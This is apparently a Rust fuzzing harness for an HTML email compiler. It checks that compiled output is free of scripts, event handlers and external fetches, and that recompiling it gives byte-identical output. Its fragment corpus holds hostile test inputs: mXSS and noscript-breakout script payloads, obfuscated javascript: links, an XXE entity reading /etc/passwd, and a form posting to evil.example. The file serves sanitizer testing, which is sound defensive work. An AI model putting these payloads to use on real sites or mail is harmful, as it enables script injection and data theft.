//! Deterministic differential idempotence fuzzer.
//!
//! Usage: `cargo run --release --example differential_fuzz -- [iterations] [seed]`
//!
//! Every iteration builds hostile HTML from a fragment corpus (mXSS,
//! foreign content, VML/MSO, CDATA, CSS escapes/at-rules/fetch
//! functions, IDN/lookalike hosts, redirect wrappers, protocol
//! smuggling, entity/bidi/attribute smuggling) with deterministic
//! mutations, then asserts:
//!   1. `verify::scan_compiled(compile(x).html).is_clean()` — zero
//!      external fetches, scripts/active elements, event handlers or
//!      CSS fetches; CID images only.
//!   2. Recompiling the compiled output with the same assets is
//!      byte-identical (html, text, parts, edition hash).
//!
//! Work is split over threads by seed partition; the iteration count
//! printed is the exact number executed. Any failure prints the input
//! and exits non-zero. No RNG, clock or network input beyond the seed
//! argument: the same seed always runs the same corpus.

use rout_post_engine::compile::{compile, LocalAsset};
use rout_post_engine::verify::scan_compiled;
use std::time::Instant;

const FRAGMENTS: &[&str] = &[
    "<p style=\"color:red\">text</p>",
    "<p style=\"background-image:image-set(url(https://t.example/a.png) 1x);color:blue\">z</p>",
    "<p style=\"cursor:u\\72l(https://t.example/c.cur),auto\">c</p>",
    "<svg><math><mtext><script>alert(1)</script></mtext></math></svg>",
    "<math><annotation-xml encoding=\"text/html\"><style><img src=x onerror=y></style></annotation-xml></math>",
    "<form><math><mtext></form><form><mglyph><style></math><img src=x onerror=alert(1)>",
    "<!--[if mso]><v:shape><v:imagedata src=\"https://t.example/v.png\"/></v:shape><![endif]-->",
    "<![if mso]><table><tr><td>outlook</td></tr></table><![endif]>",
    "<![if !mso]><p>revealed</p><![endif]>",
    "<v:rect><v:textbox><p>vml</p></v:textbox></v:rect>",
    "<o:p>office</o:p><w:sdt><p>word</p></w:sdt>",
    "<![CDATA[<script>alert(1)</script><img src=x onerror=y>]]>",
    "<!DOCTYPE html [ <!ENTITY xxe SYSTEM \"file:///etc/passwd\"> ]>",
    "<?xml version=\"1.0\"?>",
    "<!--><script>alert(1)</script>",
    "<style>@import url(https://f.example/x.css);p{color:#111}</style>",
    "<style>@font-face{font-family:X;src:url(https://f.example/x.woff2)}@media (max-width:600px){p{color:green}}</style>",
    "<style>.pixel{display:none} p:hover{color:red} a:visited{color:purple}</style>",
    "<a href=\"https://l.facebook.com/l.php?u=https%3A%2F%2Fexample.com%2F%3Futm_source%3Dx\">l</a>",
    "<a href=\"https://example.com/go?next=https%3A%2F%2Fdest.example%2Flanding\">l</a>",
    "<a href=\"https://t.co/abc123\">short</a>",
    "<a href=\"&#106;avascript:alert(1)\">x</a>",
    "<a href=\"java&Tab;script:alert(1)\">x</a>",
    "<a href=\"https://xn--80ak6aa92e.com/\">idn</a>",
    "<a href=\"https://r0ut.be/\">lookalike</a>",
    "<a href=\"https://127.0.0.1/admin\">loopback</a>",
    "<a href=\"https://example.com/?id=1;utm_source=x&fbclid=y\">tracked</a>",
    "<a href=\"mailto:hello@routpost.eu\">mail</a>",
    "<img src=\"hero.png\" alt=\"Hero\" width=\"600\" height=\"400\">",
    "<img src=\"https://tracker.example/p.gif\" width=\"1\" height=\"1\">",
    "<img src=\"hero.png\" class=\"pixel\" onerror=\"x()\" srcset=\"https://t.example/2x.png 2x\">",
    "<form action=\"https://evil.example/collect\"><input name=\"e\" type=\"image\" src=\"https://t.example/b.png\"></form>",
    "<p onclick=\"x()\" background=\"https://t.example/bg.png\">y</p>",
    "<iframe srcdoc=\"<script>alert(1)</script>\"></iframe>",
    "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\">",
    "<details open ontoggle=\"alert(1)\"><summary>x</summary></details>",
    "<p>\u{202e}bidi\u{202c} text &amp; entities &#169;</p>",
    "<div><span>unclosed",
    "</p></div>stray",
    "plain text <b>bold</b> &unknown; &#xZZ;",
    "<table background=\"https://t.example/bg.png\"><tr><td>cell</td></tr></table>",
    "<p style=\"display:\\6e one;color:transparent;font-size:0px\">hidden</p>",
    "<a href=\"https://example.com\" href=\"javascript:alert(1)\" ping=\"https://t.example/p\">dup</a>",
];

struct Rng(u64);

impl Rng {
    fn next(&mut self) -> u64 {
        let mut x = self.0;
        x ^= x << 13;
        x ^= x >> 7;
        x ^= x << 17;
        self.0 = x;
        x
    }
    #[allow(clippy::cast_possible_truncation)]
    fn below(&mut self, n: usize) -> usize {
        (self.next() % (n as u64)) as usize
    }
}

fn asset() -> LocalAsset {
    LocalAsset {
        name: "hero.png".to_string(),
        content_type: "image/png".to_string(),
        bytes: vec![0x89, b'P', b'N', b'G', 1, 2, 3, 4],
    }
}

fn build_input(rng: &mut Rng) -> String {
    let mut html = String::new();
    let parts = 1 + rng.below(4);
    for _ in 0..parts {
        html.push_str(FRAGMENTS[rng.below(FRAGMENTS.len())]);
    }
    // Deterministic mutations: truncate, duplicate a fragment, splice
    // a hostile token at a char boundary, or flip a byte to markup.
    match rng.below(4) {
        0 => {
            let mut cut = rng.below(html.len() + 1);
            while cut > 0 && !html.is_char_boundary(cut) {
                cut -= 1;
            }
            html.truncate(cut);
        }
        1 => {
            let frag = FRAGMENTS[rng.below(FRAGMENTS.len())];
            html.push_str(frag);
        }
        2 => {
            const TOKENS: &[&str] = &[
                "<script>",
                "</style>",
                "<!--",
                "-->",
                "<![CDATA[",
                "]]>",
                "onerror=",
                "url(",
                "@import",
                "javascript:",
                "<svg>",
                "</math>",
                "\\72",
                "&#106;",
                "\"",
                "'",
                "<",
                ">",
                "\u{202e}",
            ];
            let token = TOKENS[rng.below(TOKENS.len())];
            let mut at = rng.below(html.len() + 1);
            while at > 0 && !html.is_char_boundary(at) {
                at -= 1;
            }
            html.insert_str(at, token);
        }
        _ => {
            if !html.is_empty() {
                let mut at = rng.below(html.len());
                while at > 0 && !html.is_char_boundary(at) {
                    at -= 1;
                }
                html.replace_range(at..at, "<");
            }
        }
    }
    html
}

fn run_partition(iterations: u64, seed: u64) -> Result<u64, String> {
    let assets = [asset()];
    let mut rng = Rng(seed | 1);
    for iteration in 0..iterations {
        let html = build_input(&mut rng);
        let edition = compile(&html, &assets).map_err(|e| {
            format!("seed {seed} iteration {iteration}: compile error {e}: {html:?}")
        })?;
        let scan = scan_compiled(&edition.html);
        if !scan.is_clean() {
            return Err(format!(
                "seed {seed} iteration {iteration}: second scan not clean\n  input: {html:?}\n  output: {:?}\n  violations: {:?}",
                edition.html, scan.violations
            ));
        }
        let again = compile(&edition.html, &assets).map_err(|e| {
            format!(
                "seed {seed} iteration {iteration}: recompile error {e}: {:?}",
                edition.html
            )
        })?;
        if again.html != edition.html
            || again.text != edition.text
            || again.parts != edition.parts
            || again.edition_hash_hex != edition.edition_hash_hex
        {
            return Err(format!(
                "seed {seed} iteration {iteration}: not idempotent\n  input: {html:?}\n  first: {:?}\n  second: {:?}",
                edition.html, again.html
            ));
        }
    }
    Ok(iterations)
}

fn main() {
    let args: Vec<String> = std::env::args().collect();
    let iterations: u64 = args
        .get(1)
        .and_then(|a| a.parse().ok())
        .unwrap_or(2_000_000);
    let seed: u64 = args
        .get(2)
        .and_then(|a| a.parse().ok())
        .unwrap_or(0x5eed_2026_1230);
    let threads = std::thread::available_parallelism()
        .map_or(1, std::num::NonZeroUsize::get)
        .min(8);
    let started = Instant::now();
    let per_thread = iterations / threads as u64;
    let remainder = iterations % threads as u64;
    let mut handles = Vec::new();
    for t in 0..threads {
        let count = per_thread + u64::from((t as u64) < remainder);
        let partition_seed = seed ^ (t as u64).wrapping_mul(0x9e37_79b9_7f4a_7c15);
        handles.push(std::thread::spawn(move || {
            run_partition(count, partition_seed)
        }));
    }
    let mut executed: u64 = 0;
    for handle in handles {
        match handle.join() {
            Ok(Ok(count)) => executed += count,
            Ok(Err(message)) => {
                eprintln!("FAIL: {message}");
                std::process::exit(1);
            }
            Err(_) => {
                eprintln!("FAIL: fuzz thread panicked");
                std::process::exit(1);
            }
        }
    }
    assert_eq!(executed, iterations, "exact iteration count");
    println!(
        "PASS differential_fuzz iterations={executed} seed={seed:#x} threads={threads} elapsed={:?} second_scan_clean=100% idempotent=100%",
        started.elapsed()
    );
}
